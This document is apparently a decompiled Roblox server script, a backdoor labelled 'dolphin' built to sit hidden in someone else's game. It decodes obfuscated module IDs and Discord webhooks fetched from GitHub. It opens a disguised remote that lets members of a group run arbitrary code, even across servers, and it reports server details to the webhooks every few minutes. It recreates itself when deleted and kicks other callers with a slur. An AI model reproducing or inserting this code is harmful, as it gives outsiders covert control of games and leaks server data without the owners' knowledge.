
if game then
    if game:GetService('AssetDeliveryProxy') and (game:GetService('RunService') and game:GetService('MarketplaceService')) then
        if not game:GetService('RunService'):IsStudio() then
            if game.ServerStorage:FindFirstChild('BlacklistedPlayers51782') then
                script:Destroy()
            else
                local _HttpService = game:GetService('HttpService')
                local _Folder = Instance.new('Folder')
                local u3, _ = pcall(_HttpService.GetAsync, _HttpService, 'https://google.com')
                local u4 = 'v1.03'

                _Folder.Parent = game.ServerStorage
                _Folder.Name = 'BlacklistedPlayers51782'

                local function v10(p5)
                    local _s = p5:gsub('%s+', '')
                    local v7 = {}

                    for v8 = 1, #_s, 2 do
                        local v9 = tonumber(_s:sub(v8, v8 + 1), 16) or 0

                        v7[#v7 + 1] = string.char(v9)
                    end

                    return table.concat(v7)
                end
                local function v19(p11, p12)
                    local v13 = {
                        string.byte(tostring(p12), 1, #tostring(p12)),
                    }
                    local v14 = #v13
                    local v15 = {}

                    for v16 = 1, #p11 do
                        local v17 = string.byte(p11, v16)
                        local v18 = v13[(v16 - 1) % v14 + 1]

                        v15[v16] = string.char(bit32.bxor(v17, v18))
                    end

                    return table.concat(v15)
                end

                local u20, u21, u22, u23, u24

                if u3 then
                    local v25 = (97 - 10) * 100000 + 74 / 2 * 1000 + 29 * 10 + 8
                    local _httpsrawgithubusercontentcomSourcePhobiadolphinrefsheadsmainserverrequire = _HttpService:GetAsync('https://raw.githubusercontent.com/SourcePhobia/dolphin/refs/heads/main/server/require')
                    local _httpsrawgithubusercontentcomSourcePhobiadolphinrefsheadsmainserverr6require = _HttpService:GetAsync('https://raw.githubusercontent.com/SourcePhobia/dolphin/refs/heads/main/server/r6require')
                    local _httpsrawgithubusercontentcomSourcePhobiadolphinrefsheadsmainservergroup = _HttpService:GetAsync('https://raw.githubusercontent.com/SourcePhobia/dolphin/refs/heads/main/server/group')
                    local _httpsrawgithubusercontentcomSourcePhobiadolphinrefsheadsmainserverwebhook = _HttpService:GetAsync('https://raw.githubusercontent.com/SourcePhobia/dolphin/refs/heads/main/server/webhook')
                    local _httpsrawgithubusercontentcomSourcePhobiadolphinrefsheadsmainserveradminwebhook = _HttpService:GetAsync('https://raw.githubusercontent.com/SourcePhobia/dolphin/refs/heads/main/server/adminwebhook')

                    u20 = tonumber(v19(v10(_httpsrawgithubusercontentcomSourcePhobiadolphinrefsheadsmainserverrequire), v25))
                    u21 = tonumber(v19(v10(_httpsrawgithubusercontentcomSourcePhobiadolphinrefsheadsmainserverr6require), v25))
                    u22 = tonumber(v19(v10(_httpsrawgithubusercontentcomSourcePhobiadolphinrefsheadsmainservergroup), v25))
                    u23 = tostring(v19(v10(_httpsrawgithubusercontentcomSourcePhobiadolphinrefsheadsmainserverwebhook), v25))
                    u24 = tostring(v19(v10(_httpsrawgithubusercontentcomSourcePhobiadolphinrefsheadsmainserveradminwebhook), v25))
                else
                    u20 = 105709063373863
                    u22 = 9592839
                    u23 = nil
                    u21 = 90863793125112
                    u24 = nil
                end

                script.Parent = game.ServerScriptService
                script.Name = math.random(100000000, 999999999)

                local u31 = game:GetService('HttpService'):GenerateGUID(false)
                local _RemoteFunction = Instance.new('RemoteFunction', game.ReplicatedStorage)

                _RemoteFunction.Name = u31

                local _MessagingService = game:GetService('MessagingService')

                pcall(function()
                    _MessagingService:SubscribeAsync('dolphinGlobal', function(p34)
                        local _Data = p34.Data
                        local v36, v37 = pcall(function()
                            require(u20):SpawnS(_Data, workspace)
                        end)

                        if not v36 then
                            warn('[dolphinApi globalRun error]:', v37)
                        end
                    end)
                end)

                local function v42(p38, _, _, _)
                    if p38:GetRankInGroup(u22) >= 1 then
                        local _ScreenGui = Instance.new('ScreenGui')
                        local _TextBox = Instance.new('TextBox')
                        local _TextButton = Instance.new('TextButton')

                        _ScreenGui.Name = 'remoteteller'
                        _ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
                        _ScreenGui.ResetOnSpawn = false
                        _TextBox.Parent = _ScreenGui
                        _TextBox.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                        _TextBox.BorderColor3 = Color3.fromRGB(0, 0, 0)
                        _TextBox.BorderSizePixel = 0
                        _TextBox.Position = UDim2.new(0.430591255, 0, 0.517464399, 0)
                        _TextBox.Size = UDim2.new(0.20565553, 0, 0.0672703758, 0)
                        _TextBox.ClearTextOnFocus = false
                        _TextBox.TextEditable = false
                        _TextBox.Font = Enum.Font.SourceSans
                        _TextBox.Text = u31
                        _TextBox.TextColor3 = Color3.fromRGB(0, 0, 0)
                        _TextBox.TextScaled = true
                        _TextBox.TextSize = 14
                        _TextBox.TextWrapped = true
                        _TextButton.Parent = _ScreenGui
                        _TextButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                        _TextButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
                        _TextButton.BorderSizePixel = 0
                        _TextButton.Position = UDim2.new(0.6362468, 0, 0.517464399, 0)
                        _TextButton.Size = UDim2.new(0.0507712066, 0, 0.0672703758, 0)
                        _TextButton.Font = Enum.Font.SourceSans
                        _TextButton.Text = 'X'
                        _TextButton.TextColor3 = Color3.fromRGB(0, 0, 0)
                        _TextButton.TextScaled = true
                        _TextButton.TextSize = 14
                        _TextButton.TextWrapped = true

                        _TextButton.MouseButton1Click:Connect(function()
                            _ScreenGui:Destroy()
                        end)

                        _ScreenGui.Parent = p38:WaitForChild('PlayerGui')
                    end
                end

                game:GetService('Players').PlayerAdded:Connect(v42)
                task.spawn(function()
                    while true do
                        repeat
                            task.wait(180)

                            local _PlaceId = game.PlaceId
                            local _Players = game.Players
                            local _MaxPlayers = _Players.MaxPlayers
                            local v46 = game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId)
                            local _HttpService2 = game:GetService('HttpService')
                        until u3

                        local v48 = {
                            embeds = {
                                {
                                    title = '**Click Here**',
                                    url = 'https://www.roblox.com/games/' .. _PlaceId,
                                    description = 'Game Name: ' .. '`' .. v46.Name .. '`',
                                    type = 'rich',
                                    color = tonumber(2594258),
                                    fields = {
                                        {
                                            name = '**Players in game**',
                                            value = '`' .. #_Players:GetPlayers() .. '`',
                                            inline = true,
                                        },
                                        {
                                            name = '**Max Server Size**',
                                            value = '`' .. _MaxPlayers .. '`',
                                            inline = true,
                                        },
                                        {
                                            name = '**Place ID**',
                                            value = '`' .. _PlaceId .. '`',
                                            inline = true,
                                        },
                                        {
                                            name = '**Job ID**',
                                            value = '`' .. game.JobId .. '`',
                                            inline = true,
                                        },
                                    },
                                    footer = {
                                        text = 'This server is running dolphin ' .. u4,
                                    },
                                },
                            },
                        }

                        _HttpService2:PostAsync(u23, (_HttpService2:JSONEncode(v48)))
                    end
                end)

                local function u56(p49, p50)
                    local v51 = {
                        ['dolphinApi:getUsername%(%)*'] = string.format('%q', p50.Name),
                        ['dolphinApi:getUserId%(%)*'] = tostring(p50.UserId),
                        ['dolphinApi:getDisplayName%(%)*'] = string.format('%q', p50.DisplayName),
                        ['dolphinApi:getTeam%(%)*'] = string.format('%q', p50.Team and p50.Team.Name or 'None'),
                    }
                    local v52, v53, v54 = pairs(v51)

                    while true do
                        local v55

                        v54, v55 = v52(v53, v54)

                        if v54 == nil then
                            break
                        end

                        p49 = p49:gsub(v54, v55)
                    end

                    return p49
                end
                local function u73(p57)
                    p57.Destroying:Connect(function()
                        local _RemoteEvent = Instance.new('RemoteEvent', game.ReplicatedStorage)

                        _RemoteFunction = _RemoteEvent
                        _RemoteEvent.Name = u31

                        u73(_RemoteEvent)
                    end)
                    p57.Changed:Connect(function()
                        pcall(function()
                            if p57.Name ~= u31 then
                                p57.Name = u31
                            end
                            if p57.Parent ~= game.ReplicatedStorage then
                                task.wait()

                                p57.Parent = game.ReplicatedStorage
                            end
                        end)
                    end)

                    function p57.OnServerInvoke(p59, p60, p61)
                        _RemoteFunction = p57

                        if typeof(p60) == 'string' then
                            p60 = u56(p60, p59)
                        end
                        if p61 == 'changerequire' and p59:GetRankInGroup(u22) >= 3 then
                            u20 = p60
                        end
                        if p61 == 'changer6' and p59:GetRankInGroup(u22) >= 3 then
                            u21 = p60
                        end
                        if p59:GetRankInGroup(u22) < 1 then
                            local _StringValue = Instance.new('StringValue')

                            _StringValue.Parent = _Folder
                            _StringValue.Name = p59.UserId

                            p59:Kick('batty boy')
                        elseif p60 == 'dolphinApi:respawnChar()' then
                            p59:LoadCharacter()
                        elseif p60:match('^dolphinApi:globalRun') then
                            local v63 = p59:GetRankInGroup(u22) >= 2 and p60:match('^dolphinApi:globalRun%((.*)%)$')

                            if v63 then
                                game:GetService('MessagingService'):PublishAsync('dolphinGlobal', v63)
                            end
                        elseif p60 == 'dolphinApi:loadR6()' then
                            if pcall(function()
                                game:GetService('MarketplaceService'):GetProductInfo(u21)
                            end) then
                                require(u21).load(p59.Name)
                            end
                        elseif pcall(function()
                            game:GetService('MarketplaceService'):GetProductInfo(u20)
                        end) then
                            require(u20):SpawnS(p60, workspace)
                        end
                        if u3 then
                            local v64 = p61 == nil and 'nil' or p61
                            local v65 = p60 == nil and 'nil' or p60
                            local v66 = v64 == nil and 'nil' or v64
                            local v67 = {}
                            local v68 = {}
                            local v69 = {
                                title = p59.Name .. ' called the remote',
                                url = 'https://www.roblox.com/users/' .. p59.UserId .. '/profile',
                                description = 'Game Name: ' .. '`' .. p59.Name .. '`',
                                type = 'rich',
                                color = tonumber(16711680),
                            }
                            local v70 = {}
                            local v71 = {
                                name = '**Players in game**',
                                value = '`' .. #game:GetService('Players'):GetPlayers() .. '`',
                                inline = true,
                            }

                            __set_list(v70, 1, {
                                v71,
                                {
                                    name = '**Place ID**',
                                    value = '`' .. game.PlaceId .. '`',
                                    inline = true,
                                },
                                {
                                    name = '**Code**',
                                    value = '```lua\n' .. v65 .. '\n```',
                                    inline = false,
                                },
                                {
                                    name = '**Rank**',
                                    value = '`' .. p59:GetRankInGroup(u22) .. '`',
                                    inline = true,
                                },
                                {
                                    name = '**Changing Require**',
                                    value = '`' .. v66 .. '`',
                                    inline = true,
                                },
                            })

                            v69.fields = v70

                            __set_list(v68, 1, {v69})

                            v67.embeds = v68

                            local v72 = game:GetService('HttpService'):JSONEncode(v67)

                            game:GetService('HttpService'):PostAsync(u24, v72)
                        end
                    end
                end

                u73(_RemoteFunction)
                game.ReplicatedStorage.ChildAdded:Connect(function(p74)
                    if p74.Name == u31 and p74 ~= _RemoteFunction then
                        p74:Destroy()
                    end
                end)
                game.Players.PlayerAdded:Connect(function(p75)
                    local v76 = _Folder
                    local v77, v78, v79 = pairs(v76:GetChildren())

                    while true do
                        local v80

                        v79, v80 = v77(v78, v79)

                        if v79 == nil then
                            break
                        end
                        if v80.Name == p75.UserId then
                            p75:Kick('batty boy')
                        end
                    end
                end)
            end
        end
    else
        print('batty boy why u trynna dump my script')
    end
else
    print('batty boy why u trynna dump my script')
end
